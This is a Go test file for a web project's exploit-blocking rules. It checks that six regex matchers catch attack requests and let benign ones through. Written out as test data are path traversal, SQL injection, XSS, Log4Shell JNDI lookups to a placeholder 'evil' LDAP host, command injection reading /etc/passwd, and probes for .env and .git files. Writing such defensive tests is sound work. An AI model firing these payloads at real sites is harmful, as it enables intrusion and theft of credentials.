package web

import (
	"regexp"
	"testing"

	"cpm/internal/i18n"
	"cpm/internal/models"
)

func TestSetTemplates(t *testing.T) {
	seen := map[string]bool{}
	for _, k := range []setKind{headerKind, snippetKind} {
		for _, tpl := range k.Templates {
			if seen[tpl.Name] {
				t.Errorf("duplicate template name %s", tpl.Name)
			}
			seen[tpl.Name] = true
			if err := validateSet(models.Set{Name: tpl.Name, Body: tpl.Body}); err != nil {
				t.Errorf("%s: %v", tpl.Name, err)
			}
			if !i18n.Has(tpl.Description) {
				t.Errorf("%s: missing message %s", tpl.Name, tpl.Description)
			}
		}
	}
}

func TestBlockExploits(t *testing.T) {
	rx := map[string]*regexp.Regexp{}
	for _, m := range regexp.MustCompile("(?m)^@(exploit_\\w+) (?:vars_regexp \\S+|path_regexp) `([^`]+)`$").FindAllStringSubmatch(blockExploits, -1) {
		re, err := regexp.Compile(m[2])
		if err != nil {
			t.Fatalf("%s: %v", m[1], err)
		}
		rx[m[1]] = re
	}
	if len(rx) != 6 {
		t.Fatalf("found %d regex matchers, want 6", len(rx))
	}
	for _, c := range []struct {
		matcher, input string
		blocked        bool
	}{
		{"exploit_traversal", "/download?file=../../etc/passwd", true},
		{"exploit_traversal", "/a/%2e%2e%2f%2e%2e%2fwin.ini", true},
		{"exploit_inject", "/?page=php://filter/resource=index", true},
		{"exploit_sqli", "id=1%20UNION%20SELECT%20password", true},
		{"exploit_sqli", "q=%27%20or%201%3d1", true},
		{"exploit_xss", "q=%3Cscript%3Ealert(1)%3C/script%3E", true},
		{"exploit_rce", "/?x=${jndi:ldap://evil/a}", true},
		{"exploit_rce", "/?x=%24%7bjndi:ldap://evil/a%7d", true},
		{"exploit_rce", "/?cmd=;cat%20/etc/passwd", true},
		{"exploit_files", "/.env", true},
		{"exploit_files", "/.git/config", true},
		{"exploit_files", "/backup.sql", true},

		{"exploit_traversal", "/photos/2024/../", true},
		{"exploit_inject", "/login?redirect_uri=https://app.example.com/callback", false},
		{"exploit_sqli", "q=select%20a%20color", false},
		{"exploit_xss", "q=online+shop&sort=price", false},
		{"exploit_rce", "/?a=1&&id=5", false},
		{"exploit_files", "/.well-known/acme-challenge/abc", false},
		{"exploit_files", "/.cpm/gallery/index.html", false},
		{"exploit_files", "/.github/workflows", false},
	} {
		if got := rx[c.matcher].MatchString(c.input); got != c.blocked {
			t.Errorf("%s(%q) = %v, want %v", c.matcher, c.input, got, c.blocked)
		}
	}
}
